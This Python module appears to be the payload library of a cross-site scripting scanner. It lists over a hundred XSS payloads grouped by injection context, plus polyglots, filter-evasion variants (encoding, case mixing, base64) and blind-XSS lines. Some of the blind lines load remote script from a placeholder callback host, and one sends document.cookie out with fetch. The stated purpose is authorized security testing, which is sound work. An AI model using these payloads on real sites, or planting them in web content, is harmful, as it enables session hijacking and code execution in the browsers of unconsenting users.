"""
Comprehensive XSS payload library.

Every payload here is standard, widely-published XSS testing material (the
same families documented by OWASP's XSS Filter Evasion Cheat Sheet,
PortSwigger's XSS cheat sheet, and PayloadsAllTheThings) — nothing novel or
exploit-grade, just the working set a scanner needs to cover common
injection contexts and common naive-filter bypasses.

Payloads are grouped by PayloadEntry.context (the output context they are
designed to break out of) and carry a `technique` label and `tags` so the
selector/report can explain *why* a given string was chosen instead of just
firing a wordlist.

All payloads use a benign, easily-greppable marker function name
(`alert(1)` / a scanner-controlled callback) — this library never encodes
any real attacker infrastructure. Blind-XSS entries use an explicit
`{callback}` placeholder that the operator must fill in with their own
authorized collaborator/webhook domain; nothing here ships a working
third-party callback.

v0.4.0: added missing contexts from the master spec:
  - unquoted_attribute: value=INPUT (no quotes at all)
  - event_handler:      onclick=INPUT (already inside an event handler)
  - svg:                inside an <svg> element
  - template_literal:   inside `...${INPUT}...`
  - dom_sink:           fed into innerHTML/document.write/eval sinks
  - style_attribute:    inside style="INPUT"
"""
from dataclasses import dataclass, field
from typing import List


@dataclass(frozen=True)
class PayloadEntry:
    payload: str
    context: str          # html_text | attribute | unquoted_attribute | event_handler |
                          # javascript | template_literal | url | css | style_attribute |
                          # html_comment | svg | dom_sink | polyglot | blind
    technique: str         # short human label, shown in reports
    tags: List[str] = field(default_factory=list)  # e.g. "waf_evasion", "no_parens", "no_space", "event_handler"


# --------------------------------------------------------------------------- #
# HTML TEXT CONTEXT — reflected directly into HTML body content
# --------------------------------------------------------------------------- #
HTML_TEXT: List[PayloadEntry] = [
    PayloadEntry("<svg/onload=alert(1)>", "html_text", "SVG onload", ["event_handler", "no_space"]),
    PayloadEntry("<img src=x onerror=alert(1)>", "html_text", "IMG onerror", ["event_handler"]),
    PayloadEntry("<body onload=alert(1)>", "html_text", "BODY onload", ["event_handler"]),
    PayloadEntry("<iframe src=javascript:alert(1)>", "html_text", "IFRAME javascript: src", ["uri_scheme"]),
    PayloadEntry("<video><source onerror=alert(1)>", "html_text", "VIDEO/SOURCE onerror", ["event_handler", "html5"]),
    PayloadEntry("<audio src=x onerror=alert(1)>", "html_text", "AUDIO onerror", ["event_handler", "html5"]),
    PayloadEntry("<details open ontoggle=alert(1)>", "html_text", "DETAILS ontoggle (no user interaction needed)", ["event_handler", "html5"]),
    PayloadEntry("<marquee onstart=alert(1)>", "html_text", "MARQUEE onstart (legacy, still parses in most engines)", ["event_handler", "legacy"]),
    PayloadEntry("<select autofocus onfocus=alert(1)>", "html_text", "SELECT autofocus/onfocus", ["event_handler", "autofocus"]),
    PayloadEntry("<textarea autofocus onfocus=alert(1)>", "html_text", "TEXTAREA autofocus/onfocus", ["event_handler", "autofocus"]),
    PayloadEntry("<input autofocus onfocus=alert(1)>", "html_text", "INPUT autofocus/onfocus", ["event_handler", "autofocus"]),
    PayloadEntry("<math><mtext><table><mglyph><style><![CDATA[</style><img src=x onerror=alert(1)>]]>", "html_text", "MathML/CDATA mutation smuggle", ["mutation", "waf_evasion"]),
    PayloadEntry("<object data=javascript:alert(1)>", "html_text", "OBJECT data javascript:", ["uri_scheme"]),
    PayloadEntry("<embed src=javascript:alert(1)>", "html_text", "EMBED src javascript:", ["uri_scheme"]),
    PayloadEntry("<form><button formaction=javascript:alert(1)>x", "html_text", "FORM/BUTTON formaction", ["uri_scheme"]),
    PayloadEntry("<isindex type=image src=1 onerror=alert(1)>", "html_text", "ISINDEX onerror (legacy)", ["event_handler", "legacy"]),
    PayloadEntry("<svg><animate onbegin=alert(1) attributeName=x dur=1s>", "html_text", "SVG animate onbegin", ["event_handler", "svg"]),
    PayloadEntry("<svg><script>alert(1)</script></svg>", "html_text", "SVG nested script", ["script_tag"]),
    PayloadEntry("<template><script>alert(1)</script></template>", "html_text", "TEMPLATE nested script (sink dependent)", ["script_tag", "html5"]),
    PayloadEntry("<script>alert(1)</script>", "html_text", "Plain script tag (baseline / unfiltered check)", ["script_tag", "baseline"]),
]

# --------------------------------------------------------------------------- #
# ATTRIBUTE CONTEXT — reflected inside a QUOTED HTML attribute  value="INPUT"
# --------------------------------------------------------------------------- #
ATTRIBUTE: List[PayloadEntry] = [
    PayloadEntry('" onmouseover="alert(1)" x="', "attribute", 'Double-quote breakout + onmouseover', ["event_handler", "double_quote"]),
    PayloadEntry("' onmouseover='alert(1)' x='", "attribute", "Single-quote breakout + onmouseover", ["event_handler", "single_quote"]),
    PayloadEntry('" autofocus onfocus="alert(1)" x="', "attribute", "Double-quote breakout + autofocus/onfocus", ["event_handler", "autofocus", "double_quote"]),
    PayloadEntry("' autofocus onfocus='alert(1)' x='", "attribute", "Single-quote breakout + autofocus/onfocus", ["event_handler", "autofocus", "single_quote"]),
    PayloadEntry('"><svg onload=alert(1)>', "attribute", "Full tag breakout from attribute", ["tag_breakout", "double_quote"]),
    PayloadEntry("'><svg onload=alert(1)>", "attribute", "Full tag breakout from attribute (single quote)", ["tag_breakout", "single_quote"]),
    PayloadEntry('" style="animation-name:x" onanimationstart="alert(1)" x="', "attribute", "CSS animation event handler", ["event_handler", "css_animation"]),
    PayloadEntry('"><img src=x onerror=alert(1)>', "attribute", "Tag breakout via IMG onerror", ["tag_breakout"]),
    PayloadEntry('`onmouseover=alert(1)`', "attribute", "Backtick-delimited attribute breakout (legacy IE/quirks parsers)", ["backtick", "quirks"]),
    PayloadEntry('" onpointerover="alert(1)" x="', "attribute", "Modern onpointerover handler (bypasses onmouseover-only filters)", ["event_handler", "waf_evasion", "double_quote"]),
    PayloadEntry('" onanimationend="alert(1)" style="animation-name:spin" x="', "attribute", "Animation end event handler", ["event_handler", "double_quote"]),
    PayloadEntry('" ontransitionend="alert(1)" style="transition:all 1ms" x="', "attribute", "CSS transition event handler", ["event_handler", "double_quote"]),
]

# --------------------------------------------------------------------------- #
# UNQUOTED ATTRIBUTE CONTEXT — reflected as  value=INPUT  (no surrounding quotes)
# --------------------------------------------------------------------------- #
UNQUOTED_ATTRIBUTE: List[PayloadEntry] = [
    PayloadEntry(" onmouseover=alert(1) x=", "unquoted_attribute", "Space breakout + onmouseover", ["event_handler", "unquoted"]),
    PayloadEntry(" autofocus onfocus=alert(1) x=", "unquoted_attribute", "Space breakout + autofocus/onfocus", ["event_handler", "autofocus", "unquoted"]),
    PayloadEntry("><svg onload=alert(1)>", "unquoted_attribute", "Full tag breakout (no quote needed)", ["tag_breakout", "unquoted"]),
    PayloadEntry(" onpointerover=alert(1) x=", "unquoted_attribute", "Space breakout + onpointerover", ["event_handler", "unquoted"]),
    PayloadEntry("/><svg onload=alert(1)>", "unquoted_attribute", "Self-close + tag injection", ["tag_breakout", "unquoted"]),
    PayloadEntry("\tonclick=alert(1) x=", "unquoted_attribute", "Tab-separated event handler injection", ["event_handler", "unquoted", "waf_evasion"]),
]

# --------------------------------------------------------------------------- #
# EVENT HANDLER CONTEXT — reflected directly inside an existing event handler
# e.g. <button onclick="INPUT"> or <img onerror="INPUT">
# The enclosing quotes and handler name already exist — we just inject code.
# --------------------------------------------------------------------------- #
EVENT_HANDLER: List[PayloadEntry] = [
    PayloadEntry("alert(1)", "event_handler", "Direct function call (already inside handler)", ["direct_call"]),
    PayloadEntry("alert(document.domain)", "event_handler", "Domain-scoped proof (already inside handler)", ["direct_call"]),
    PayloadEntry("(function(){alert(1)})()", "event_handler", "IIFE (already inside handler)", ["iife"]),
    PayloadEntry("eval('ale'+'rt(1)')", "event_handler", "String-concat obfuscation via eval", ["obfuscation"]),
    PayloadEntry("top['al'+'ert'](1)", "event_handler", "Property access obfuscation", ["obfuscation"]),
    PayloadEntry("setTimeout('alert(1)',0)", "event_handler", "setTimeout string execution", ["timer"]),
    PayloadEntry("javascript:alert(1)", "event_handler", "javascript: URI inside handler (href-like contexts)", ["uri_scheme"]),
    PayloadEntry("alert`1`", "event_handler", "Template literal call (no parens)", ["no_parens", "template_literal"]),
    PayloadEntry("(alert)(1)", "event_handler", "Wrapped function call (parens filter bypass)", ["no_parens"]),
]

# --------------------------------------------------------------------------- #
# JAVASCRIPT CONTEXT — reflected inside a <script> block, inline handler, or
# JS string/template literal
# --------------------------------------------------------------------------- #
JAVASCRIPT: List[PayloadEntry] = [
    PayloadEntry("';alert(1);//", "javascript", "Single-quoted string breakout + line comment", ["string_breakout", "single_quote"]),
    PayloadEntry('";alert(1);//', "javascript", "Double-quoted string breakout + line comment", ["string_breakout", "double_quote"]),
    PayloadEntry("';alert(1);'", "javascript", "Single-quoted string breakout, re-close string", ["string_breakout", "single_quote"]),
    PayloadEntry("`;alert(1);`", "javascript", "Template literal breakout", ["string_breakout", "template_literal"]),
    PayloadEntry("${alert(1)}", "javascript", "Template literal expression injection", ["template_literal", "expression"]),
    PayloadEntry("</script><script>alert(1)</script>", "javascript", "Script tag close + re-open", ["tag_breakout"]),
    PayloadEntry("-alert(1)-", "javascript", "Arithmetic-context expression injection (numeric context)", ["expression", "numeric_context"]),
    PayloadEntry("\\';alert(1);//", "javascript", "Escaped-quote-aware string breakout", ["string_breakout", "escape_aware"]),
    PayloadEntry("';(function(){alert(1)})();//", "javascript", "IIFE injection after string breakout", ["string_breakout", "iife"]),
    PayloadEntry("</script><svg onload=alert(1)>", "javascript", "Script close + non-script tag execution", ["tag_breakout", "context_pivot"]),
    PayloadEntry("+alert(1)+\"", "javascript", "Concatenation-context expression injection", ["expression", "concat_context"]),
    PayloadEntry("'};alert(1);//", "javascript", "Object-close + breakout", ["string_breakout", "object_break"]),
    PayloadEntry('\\"};alert(1);//', "javascript", "Escaped-double + object close breakout", ["string_breakout", "escape_aware"]),
]

# --------------------------------------------------------------------------- #
# TEMPLATE LITERAL CONTEXT — inside `${INPUT}` or `text ${INPUT} text`
# --------------------------------------------------------------------------- #
TEMPLATE_LITERAL: List[PayloadEntry] = [
    PayloadEntry("${alert(1)}", "template_literal", "Direct expression injection", ["expression"]),
    PayloadEntry("${alert(document.domain)}", "template_literal", "Domain-scoped expression", ["expression"]),
    PayloadEntry("`;alert(1);//", "template_literal", "Template literal close + statement", ["string_breakout"]),
    PayloadEntry("`};alert(1);//", "template_literal", "Template literal + block close", ["string_breakout"]),
    PayloadEntry("${(()=>alert(1))()}", "template_literal", "Arrow-function IIFE in template", ["expression", "iife"]),
    PayloadEntry("${eval('alert(1)')}", "template_literal", "Eval inside template expression", ["expression", "obfuscation"]),
    PayloadEntry("</script><script>alert(1)</script>", "template_literal", "Script-close from inside template literal in script block", ["tag_breakout"]),
]

# --------------------------------------------------------------------------- #
# SVG CONTEXT — reflected inside an <svg> element
# --------------------------------------------------------------------------- #
SVG: List[PayloadEntry] = [
    PayloadEntry("<script>alert(1)</script>", "svg", "Script tag inside SVG (SVG allows inline scripts)", ["script_tag"]),
    PayloadEntry('<animate attributeName="href" values="javascript:alert(1)" />', "svg", "SVG animate href to javascript: URI", ["uri_scheme", "svg"]),
    PayloadEntry('<set attributeName="onmouseover" to="alert(1)"/>', "svg", "SVG set event handler attribute", ["event_handler", "svg"]),
    PayloadEntry('<a href="javascript:alert(1)"><text>Click</text></a>', "svg", "SVG anchor with javascript: href", ["uri_scheme", "svg"]),
    PayloadEntry('<image href="x" onerror="alert(1)"/>', "svg", "SVG image onerror (non-standard but parsed by some engines)", ["event_handler", "svg"]),
    PayloadEntry("onload=alert(1)", "svg", "SVG tag attribute injection (when inside <svg ...INPUT>)", ["event_handler", "svg"]),
    PayloadEntry('<foreignObject><body onload=alert(1)></foreignObject>', "svg", "SVG foreignObject escape to HTML", ["event_handler", "svg", "html5"]),
]

# --------------------------------------------------------------------------- #
# STYLE ATTRIBUTE CONTEXT — inside style="INPUT"
# --------------------------------------------------------------------------- #
STYLE_ATTRIBUTE: List[PayloadEntry] = [
    PayloadEntry("color:expression(alert(1))", "style_attribute", "IE CSS expression inside style attribute", ["legacy", "expression"]),
    PayloadEntry('animation-name:x" onanimationstart="alert(1)', "style_attribute", "Break out of style value into event handler", ["tag_breakout"]),
    PayloadEntry('x;background:url(javascript:alert(1))', "style_attribute", "javascript: URI in style background", ["uri_scheme", "legacy"]),
    PayloadEntry('"><script>alert(1)</script>', "style_attribute", "Full breakout from style attribute", ["tag_breakout"]),
    PayloadEntry("x\\0022 onmouseover=\\0022alert(1)", "style_attribute", "CSS unicode null-escape quote bypass", ["waf_evasion", "unicode_escape"]),
]

# --------------------------------------------------------------------------- #
# DOM SINK CONTEXT — value is fed into innerHTML/document.write/eval/etc.
# The payload must survive the DOM parsing and execute in-browser.
# These are used specifically when DOM analysis identifies a source→sink flow.
# --------------------------------------------------------------------------- #
DOM_SINK: List[PayloadEntry] = [
    PayloadEntry("<img src=x onerror=alert(1)>", "dom_sink", "IMG onerror (innerHTML sink)", ["event_handler"]),
    PayloadEntry("<svg onload=alert(1)>", "dom_sink", "SVG onload (innerHTML sink)", ["event_handler"]),
    PayloadEntry("<script>alert(1)</script>", "dom_sink", "Script tag (document.write sink)", ["script_tag"]),
    PayloadEntry("<iframe src=javascript:alert(1)>", "dom_sink", "IFRAME javascript: (innerHTML/document.write)", ["uri_scheme"]),
    PayloadEntry("alert(1)", "dom_sink", "Direct call (eval/Function sink)", ["direct_call"]),
    PayloadEntry("'};alert(1)//", "dom_sink", "String breakout (eval with string context)", ["string_breakout"]),
    PayloadEntry("<img/src=x onerror=alert(1)>", "dom_sink", "IMG self-closing onerror (insertAdjacentHTML)", ["event_handler"]),
    PayloadEntry("javascript:alert(1)", "dom_sink", "javascript: URI (location.href / anchor sink)", ["uri_scheme"]),
]

# --------------------------------------------------------------------------- #
# URL CONTEXT — reflected as the value of href / src / action / formaction
# --------------------------------------------------------------------------- #
URL: List[PayloadEntry] = [
    PayloadEntry("javascript:alert(1)", "url", "javascript: URI scheme", ["uri_scheme"]),
    PayloadEntry("javascript:alert(document.domain)", "url", "javascript: URI scheme, domain-scoped proof", ["uri_scheme"]),
    PayloadEntry("data:text/html,<script>alert(1)</script>", "url", "data: URI HTML smuggle", ["uri_scheme", "data_uri"]),
    PayloadEntry("java\tscript:alert(1)", "url", "Tab-split scheme (bypasses naive 'javascript:' string filters)", ["uri_scheme", "waf_evasion"]),
    PayloadEntry(" &#14;javascript:alert(1)", "url", "Leading control-char scheme bypass", ["uri_scheme", "waf_evasion"]),
    PayloadEntry("//evil-marker.example/x", "url", "Protocol-relative URL redirection probe (open-redirect adjacent)", ["redirect_probe"]),
    PayloadEntry("JaVaScRiPt:alert(1)", "url", "Mixed-case javascript: scheme bypass", ["uri_scheme", "waf_evasion", "case_variation"]),
    PayloadEntry("&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;:alert(1)", "url", "Entity-encoded javascript: scheme", ["uri_scheme", "waf_evasion", "entity_encoding"]),
]

# --------------------------------------------------------------------------- #
# CSS CONTEXT — reflected inside a <style> block or style="" attribute
# --------------------------------------------------------------------------- #
CSS: List[PayloadEntry] = [
    PayloadEntry("</style><svg onload=alert(1)>", "css", "Style tag close + tag injection", ["tag_breakout"]),
    PayloadEntry("expression(alert(1))", "css", "CSS expression() (legacy IE)", ["legacy", "expression"]),
    PayloadEntry("background:url(javascript:alert(1))", "css", "CSS url() javascript: scheme (legacy)", ["legacy", "uri_scheme"]),
    PayloadEntry("*{x:expression(alert(1))}", "css", "Universal-selector expression() injection", ["legacy", "expression"]),
]

# --------------------------------------------------------------------------- #
# HTML COMMENT CONTEXT — reflected inside <!-- INPUT -->
# --------------------------------------------------------------------------- #
HTML_COMMENT: List[PayloadEntry] = [
    PayloadEntry("--><svg onload=alert(1)>", "html_comment", "Comment close + tag injection", ["tag_breakout"]),
    PayloadEntry("--!><svg onload=alert(1)>", "html_comment", "Malformed comment close (bypasses naive '-->' filters)", ["tag_breakout", "waf_evasion"]),
    PayloadEntry("--></script><svg onload=alert(1)>", "html_comment", "Comment close + script close + tag injection (comment inside a script block)", ["tag_breakout", "context_pivot"]),
    PayloadEntry("<!--<script>alert(1)</script>-->", "html_comment", "Nested comment with script (IE conditional comment)", ["script_tag", "legacy"]),
]

# --------------------------------------------------------------------------- #
# POLYGLOTS — designed to fire across multiple contexts at once
# --------------------------------------------------------------------------- #
POLYGLOT: List[PayloadEntry] = [
    PayloadEntry(
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(1)//>\\x3e",
        "polyglot",
        "Classic multi-context polyglot (breaks out of script/style/title/textarea/attribute/comment simultaneously)",
        ["polyglot", "waf_evasion"],
    ),
    PayloadEntry(
        '"><svg/onload=alert(1)>//\'><svg/onload=alert(1)>',
        "polyglot",
        "Dual-quote attribute+tag breakout polyglot",
        ["polyglot"],
    ),
    PayloadEntry(
        "'\"><img src=x onerror=alert(1)>",
        "polyglot",
        "Quote-agnostic IMG onerror polyglot",
        ["polyglot", "event_handler"],
    ),
    PayloadEntry(
        "</script></style></title></textarea><svg onload=alert(1)>",
        "polyglot",
        "Multi-tag-close breakout polyglot",
        ["polyglot", "tag_breakout"],
    ),
]

# --------------------------------------------------------------------------- #
# WAF-EVASION VARIANTS
# --------------------------------------------------------------------------- #
EVASION: List[PayloadEntry] = [
    PayloadEntry("<SvG/OnLoAd=alert(1)>", "html_text", "Mixed-case tag/attribute (bypasses case-sensitive keyword filters)", ["waf_evasion", "case_variation"]),
    PayloadEntry("<svg\tonload=alert(1)>", "html_text", "Tab instead of space between tag and attribute", ["waf_evasion", "no_space"]),
    PayloadEntry("<svg\nonload=alert(1)>", "html_text", "Newline instead of space", ["waf_evasion", "no_space"]),
    PayloadEntry("<svg onload=&#97;lert(1)>", "html_text", "HTML entity-encoded function name", ["waf_evasion", "entity_encoding"]),
    PayloadEntry("<svg onload=al\\u0065rt(1)>", "javascript", "Unicode-escaped function name (JS context)", ["waf_evasion", "unicode_escape"]),
    PayloadEntry("<img src=x onerror=\"eval(atob('YWxlcnQoMSk='))\">", "html_text", "Base64-wrapped payload (bypasses substring/regex filters on 'alert')", ["waf_evasion", "base64", "obfuscation"]),
    PayloadEntry("<svg onload=top[String.fromCharCode(97,108,101,114,116)](1)>", "html_text", "charCode-built function name", ["waf_evasion", "obfuscation"]),
    PayloadEntry("<sVg%0Aonload%3D%22alert%281%29%22>", "html_text", "URL-encoded whitespace + attribute (bypasses naive decode-once filters)", ["waf_evasion", "url_encoding"]),
    PayloadEntry("<svg onload=alert&#040;1&#041;>", "html_text", "Entity-encoded parentheses", ["waf_evasion", "no_parens_literal"]),
    PayloadEntry("<xss id=x style=\"-o-link:'javascript:alert(1)'\" -o-link-source=current>", "html_text", "Legacy Opera -o-link handler", ["waf_evasion", "legacy"]),
    PayloadEntry("<img src=1 onerror=alert(1) style=display:none>", "html_text", "Hidden onerror (bypass visible-element filters)", ["waf_evasion", "event_handler"]),
    PayloadEntry("<a href=javascript&colon;alert(1)>click</a>", "html_text", "HTML entity colon in javascript: URI", ["waf_evasion", "entity_encoding", "uri_scheme"]),
    PayloadEntry("' onmouseover='alert`1`' x='", "attribute", "Template literal alert (no-parens bypass)", ["waf_evasion", "no_parens", "single_quote"]),
    PayloadEntry('" onmouseover="alert`1`" x="', "attribute", "Template literal alert (no-parens bypass, double quote)", ["waf_evasion", "no_parens", "double_quote"]),
]

# --------------------------------------------------------------------------- #
# BLIND XSS — OOB callback payloads
# --------------------------------------------------------------------------- #
BLIND: List[PayloadEntry] = [
    PayloadEntry('"><script src="https://{callback}/x.js"></script>', "blind", "External script include (attribute breakout)", ["blind", "oob"]),
    PayloadEntry("<script src=https://{callback}/x.js></script>", "blind", "External script include (html_text)", ["blind", "oob"]),
    PayloadEntry("<img src=x onerror=\"var s=document.createElement('script');s.src='https://{callback}/x.js';document.body.appendChild(s)\">", "blind", "Dynamic script injection via onerror", ["blind", "oob", "event_handler"]),
    PayloadEntry("<svg onload=\"fetch('https://{callback}/c?c='+document.cookie)\">", "blind", "Cookie-exfil beacon (fetch)", ["blind", "oob", "event_handler"]),
    PayloadEntry("';var s=document.createElement('script');s.src='https://{callback}/x.js';document.body.appendChild(s);//", "blind", "Script injection via JS string breakout (blind)", ["blind", "oob", "string_breakout"]),
]


ALL_ENTRIES: List[PayloadEntry] = (
    HTML_TEXT + ATTRIBUTE + UNQUOTED_ATTRIBUTE + EVENT_HANDLER + JAVASCRIPT +
    TEMPLATE_LITERAL + SVG + STYLE_ATTRIBUTE + DOM_SINK + URL + CSS +
    HTML_COMMENT + POLYGLOT + EVASION + BLIND
)

# Context name -> list of PayloadEntry, in priority order
BY_CONTEXT = {
    "html_text": HTML_TEXT,
    "attribute": ATTRIBUTE,
    "unquoted_attribute": UNQUOTED_ATTRIBUTE,
    "event_handler": EVENT_HANDLER,
    "javascript": JAVASCRIPT,
    "template_literal": TEMPLATE_LITERAL,
    "svg": SVG,
    "style_attribute": STYLE_ATTRIBUTE,
    "dom_sink": DOM_SINK,
    "url": URL,
    "css": CSS,
    "html_comment": HTML_COMMENT,
    "polyglot": POLYGLOT,
    "blind": BLIND,
}


def payload_count() -> int:
    return len(ALL_ENTRIES)
